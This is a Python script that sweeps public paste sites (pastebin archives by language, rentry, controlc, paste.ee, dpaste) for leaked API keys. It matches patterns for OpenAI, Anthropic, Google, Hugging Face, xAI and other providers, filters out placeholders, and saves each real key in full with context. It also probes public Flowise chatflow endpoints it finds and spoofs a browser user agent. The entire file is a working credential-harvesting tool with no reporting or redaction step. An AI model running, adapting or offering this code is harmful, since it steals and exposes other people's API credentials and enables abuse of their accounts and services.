#!/usr/bin/env python3
# i96453 v4 pastehost cloud-egress sweep: EXPANDED pastebin archive (all langs + /archive?page=N)
# + other paste hosts listing parse (rentry /recent, controlc pages, paste.ee/r, dpaste)
import json, os, re, time, urllib.parse
import concurrent.futures as cf
import requests

T0 = time.time()
BUDGET = 420
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
HDRS = {"User-Agent": UA, "Accept": "*/*", "Accept-Language": "en-US,en;q=0.9"}

KEY_RE = re.compile(r"(?:sk-proj-[A-Za-z0-9_\-]{20,}|sk-ant-[A-Za-z0-9_\-]{20,}|sk-or-v1-[A-Za-z0-9_\-]{20,}|sk-[A-Za-z0-9_\-]{20,}|gsk_[A-Za-z0-9]{20,}|hf_[A-Za-z0-9]{20,}|AIza[0-9A-Za-z_\-]{35}|xai-[A-Za-z0-9]{20,}|r8_[A-Za-z0-9]{20,}|rk-[A-Za-z0-9]{20,}|fw_[A-Za-z0-9]{20,})")
PLACE_RE = re.compile(r"(xxxx|your[_\-]|myApiKey|placeholder|REDACTED|dummy|example|changeme|sk-1234|12345678|abcdefgh|test-?key|sk-proj-abc|sk-ant-abc|sk-\.\.\.|AIzaSyXXXX)", re.I)
PAIR_HOST_RE = re.compile(r'["\']?apiHost["\']?\s*[:=]\s*["\'](https?://[^"\'\s,}]+)["\']')
PAIR_ID_RE = re.compile(r'["\']?chatflowid["\']?\s*[:=]\s*["\']([0-9a-fA-F\-]{8,})["\']', re.I)

events, keys_out, seen_keys, pairs = [], [], set(), set()


def log(phase, url, status, n=0, note=""):
    events.append({"phase": phase, "url": url[:200], "status": status, "n": n, "note": note[:160]})
    print(phase, status, n, url[:120], note[:100], flush=True)


def get(url, timeout=20):
    try:
        return requests.get(url, headers=HDRS, timeout=timeout, allow_redirects=True)
    except Exception:
        return None


def scan_body(phase, url, body):
    if not body:
        return
    hits = []
    for m in KEY_RE.finditer(body):
        k = m.group(0)
        if PLACE_RE.search(k) or k in seen_keys:
            continue
        seen_keys.add(k)
        hits.append(k)
        ctx = body[max(0, m.start() - 100): m.end() + 100].replace("\n", " ").replace("\r", " ")
        keys_out.append({"key": k, "source": url, "phase": phase, "ctx": ctx[:260]})
    for m in PAIR_HOST_RE.finditer(body):
        seg = body[m.start(): m.start() + 600]
        mi = PAIR_ID_RE.search(seg) or PAIR_ID_RE.search(body[max(0, m.start() - 400): m.start()])
        if mi:
            pairs.add((m.group(1), mi.group(1)))
    if hits:
        events.append({"phase": phase, "url": url[:200], "status": "HIT", "n": len(hits), "note": ",".join(h[:18] for h in hits[:5])})


def save():
    with open("out_paste.jsonl", "a") as f:
        for k in keys_out:
            f.write(json.dumps(k) + "\n")
    keys_out.clear()
    with open("paste_events.jsonl", "a") as f:
        for e in events:
            f.write(json.dumps(e) + "\n")
    events.clear()


def pb_ids(html):
    ids = re.findall(r'href="/([A-Za-z0-9]{8})(?:\?|"|/)', html)
    ids += re.findall(r'href="/raw/([A-Za-z0-9]{8})"', html)
    ids += re.findall(r'data-clipboard-text="([A-Za-z0-9]{8})"', html)
    return [i for i in dict.fromkeys(ids) if re.fullmatch(r"[A-Za-z0-9]{8}", i)]


def fetch_pb_raws(phase, ids, cap=3000):
    todo = list(dict.fromkeys(ids))[:cap]
    done = 0
    hitn = 0
    with cf.ThreadPoolExecutor(max_workers=20) as ex:
        futs = {ex.submit(get, f"https://pastebin.com/raw/{i}", 15): i for i in todo}
        for fut in cf.as_completed(futs):
            if time.time() - T0 > BUDGET:
                break
            i = futs[fut]
            try:
                r = fut.result()
            except Exception:
                continue
            done += 1
            if r is not None and r.status_code == 200 and r.text:
                before = len(keys_out)
                scan_body(phase, f"https://pastebin.com/raw/{i}", r.text[:400000])
                if len(keys_out) > before:
                    hitn += 1
    log(phase, "done", 200, done, f"of {len(todo)} hits={hitn}")


LANG_CANDIDATES = ["bash", "c", "cpp", "csharp", "css", "java", "js", "javascript", "json", "php", "python", "ruby", "sql", "xml", "html", "html4strict", "html5", "perl", "batch", "go", "rust", "ts", "typescript", "swift", "kotlin", "yaml", "markdown", "powershell", "dockerfile", "lua", "r", "vb", "vbnet", "asp", "autoit", "diff", "django", "erlang", "fortran", "haskell", "lisp", "matlab", "objectivec", "pascal", "prolog", "scala", "scheme", "smalltalk", "tcl", "verilog", "vhdl"]


def phase_pb_expand():
    allids = []
    langs = set()
    r = get("https://pastebin.com/archive", 20)
    st = r.status_code if r is not None else 0
    if st == 200 and r.text:
        ids = pb_ids(r.text)
        allids += ids
        langs |= set(re.findall(r'href="/archive/([a-z0-9+]+)"', r.text))
        log("pb-main", "https://pastebin.com/archive", st, len(ids), ",".join(ids[:3]))
    else:
        log("pb-main", "https://pastebin.com/archive", st, 0)
    langlist = [x for x in LANG_CANDIDATES if x not in langs]
    log("pb-langs", "candidates", 200, len(langlist), ",".join(langlist[:20]))
    for lg in langlist:
        if time.time() - T0 > 150:
            break
        pu = f"https://pastebin.com/archive/{lg}"
        rr = get(pu, 15)
        s2 = rr.status_code if rr is not None else 0
        if s2 == 200 and rr.text:
            ids = pb_ids(rr.text)
            allids += ids
            log("pb-lang", pu, s2, len(ids), ",".join(ids[:2]))
        else:
            log("pb-lang", pu, s2, 0)
    allids = list(dict.fromkeys(allids))
    log("pb-expand", "all-ids", 200, len(allids), ",".join(allids[:5]))
    if allids:
        fetch_pb_raws("pb-expand-raw", allids, 3000)
    save()


def phase_other():
    # rentry recent (v2 probe: 200 n=14477)
    r = get("https://rentry.co/recent", 20)
    if r is not None and r.status_code == 200 and r.text:
        ids = re.findall(r'href="/([A-Za-z0-9_-]{4,40})"', r.text)
        bad = {"recent", "terms", "privacy", "about", "login", "api", "faq", "docs", "static", "new", "r", "d", "pricing", "contact", "help"}
        ids = [i for i in dict.fromkeys(ids) if i.lower() not in bad][:300]
        log("other-rentry", "https://rentry.co/recent", 200, len(ids), ",".join(ids[:5]))
        with cf.ThreadPoolExecutor(max_workers=10) as ex:
            futs = {ex.submit(get, f"https://rentry.co/{i}/raw", 15): i for i in ids}
            for fut in cf.as_completed(futs):
                if time.time() - T0 > BUDGET:
                    break
                i = futs[fut]
                try:
                    rr = fut.result()
                except Exception:
                    continue
                if rr is not None and rr.status_code == 200 and rr.text:
                    scan_body("other-rentry-raw", f"rentry:{i}", rr.text[:300000])
        save()
    else:
        log("other-rentry", "https://rentry.co/recent", r.status_code if r is not None else 0)
    # controlc listing pages
    ccids = []
    for pg in range(1, 9):
        if time.time() - T0 > BUDGET - 60:
            break
        u = f"https://controlc.com/?page={pg}"
        rr = get(u, 20)
        st = rr.status_code if rr is not None else 0
        if st == 200 and rr.text:
            ids = re.findall(r'href="/([0-9a-f]{8})"', rr.text) + re.findall(r'controlc\.com/([0-9a-f]{8})', rr.text)
            ids = list(dict.fromkeys(ids))
            ccids += ids
            log("other-controlc", u, st, len(ids), ",".join(ids[:3]))
        else:
            log("other-controlc", u, st, 0)
    ccids = list(dict.fromkeys(ccids))[:300]
    if ccids:
        with cf.ThreadPoolExecutor(max_workers=10) as ex:
            futs = {ex.submit(get, f"https://controlc.com/{i}", 15): i for i in ccids}
            for fut in cf.as_completed(futs):
                if time.time() - T0 > BUDGET:
                    break
                i = futs[fut]
                try:
                    rr = fut.result()
                except Exception:
                    continue
                if rr is not None and rr.status_code == 200 and rr.text:
                    scan_body("other-controlc-raw", f"controlc:{i}", rr.text[:300000])
        save()
    # paste.ee/r listing
    rr = get("https://paste.ee/r", 20)
    st = rr.status_code if rr is not None else 0
    if st == 200 and rr.text:
        log("other-pasteee-snip", "https://paste.ee/r", st, len(rr.text), re.sub(r"\s+", " ", rr.text[:400]))
        hrefs = re.findall(r'href="([^"]+)"', rr.text)
        ids = [h.strip("/").split("/")[-1] for h in hrefs if re.search(r"/(r/)?[A-Za-z0-9]{5,12}$", h)]
        ids = [i for i in dict.fromkeys(ids) if i.lower() not in ("paste", "login", "register", "api", "about", "terms", "privacy", "faq", "blog", "r", "pastes", "raw", "new", "edit")][:150]
        log("other-pasteee-hrefs", "hrefs", st, len(hrefs), ",".join(hrefs[:10])[:300])
        log("other-pasteee", "https://paste.ee/r", st, len(ids), ",".join(ids[:5]))
        with cf.ThreadPoolExecutor(max_workers=8) as ex:
            futs = {ex.submit(get, f"https://paste.ee/r/{i}", 15): i for i in ids}
            for fut in cf.as_completed(futs):
                if time.time() - T0 > BUDGET:
                    break
                i = futs[fut]
                try:
                    r2 = fut.result()
                except Exception:
                    continue
                if r2 is not None and r2.status_code == 200 and r2.text:
                    scan_body("other-pasteee-raw", f"paste.ee:{i}", r2.text[:300000])
        save()
    else:
        log("other-pasteee", "https://paste.ee/r", st)
    # dpaste home
    r = get("https://dpaste.com/", 20)
    st_d = r.status_code if r is not None else 0
    log("other-dpaste", "https://dpaste.com/", st_d, len(r.text) if r is not None else 0)
    if r is not None and st_d == 200 and r.text:
        log("other-dpaste-snip", "https://dpaste.com/", st_d, len(r.text), re.sub(r"\s+", " ", r.text[:400]))
        hrefs = re.findall(r'href="([^"]+)"', r.text)
        log("other-dpaste-hrefs", "hrefs", st_d, len(hrefs), ",".join(hrefs[:15])[:300])
        dpid = [h.strip("/").split("/")[-1] for h in hrefs if re.search(r"^/[A-Za-z0-9]{8,12}$", h)]
        dpid = list(dict.fromkeys(dpid))[:100]
        if dpid:
            with cf.ThreadPoolExecutor(max_workers=8) as ex:
                futs = {ex.submit(get, f"https://dpaste.com/{i}.txt", 15): i for i in dpid}
                for fut in cf.as_completed(futs):
                    if time.time() - T0 > BUDGET:
                        break
                    i = futs[fut]
                    try:
                        r2 = fut.result()
                    except Exception:
                        continue
                    if r2 is not None and r2.status_code == 200 and r2.text:
                        scan_body("other-dpaste-raw", f"dpaste:{i}", r2.text[:300000])
            save()
    # 0x0
    r = get("https://0x0.st/", 20)
    log("other-0x0", "https://0x0.st/", r.status_code if r is not None else 0, len(r.text) if r is not None else 0)


def phase_pairs():
    for host, cid in list(pairs)[:20]:
        for p in ("public-chatflows", "public-chatbotConfig"):
            u = f"{host.rstrip('/')}/api/v1/{p}/{cid}"
            r = get(u, 20)
            st = r.status_code if r is not None else 0
            if r is not None and st == 200:
                scan_body("pair", u, r.text[:300000])
            log("pair", u, st, len(r.text) if r is not None else 0)
    save()


def main():
    try:
        phase_pb_expand()
    except Exception as e:
        log("pb-expand", "ERR", 0, 0, str(e)[:120])
    try:
        phase_other()
    except Exception as e:
        log("other", "ERR", 0, 0, str(e)[:120])
    try:
        phase_pairs()
    except Exception as e:
        log("pair", "ERR", 0, 0, str(e)[:120])
    save()
    allk = []
    if os.path.exists("out_paste.jsonl"):
        for l in open("out_paste.jsonl"):
            try:
                allk.append(json.loads(l))
            except Exception:
                pass
    with open("paste_summary.txt", "w") as f:
        f.write(f"i96453 v4 pastehost cloud-egress sweep finish {time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())}\n")
        f.write(f"elapsed={time.time()-T0:.0f}s keys={len(allk)} pairs={len(pairs)}\n")
        for k in allk:
            f.write(json.dumps(k) + "\n")
        f.write("\nEVENTS\n")
        if os.path.exists("paste_events.jsonl"):
            for l in open("paste_events.jsonl"):
                f.write(l)
        if pairs:
            f.write("\nPAIRS " + json.dumps(sorted(pairs)) + "\n")


if __name__ == "__main__":
    main()
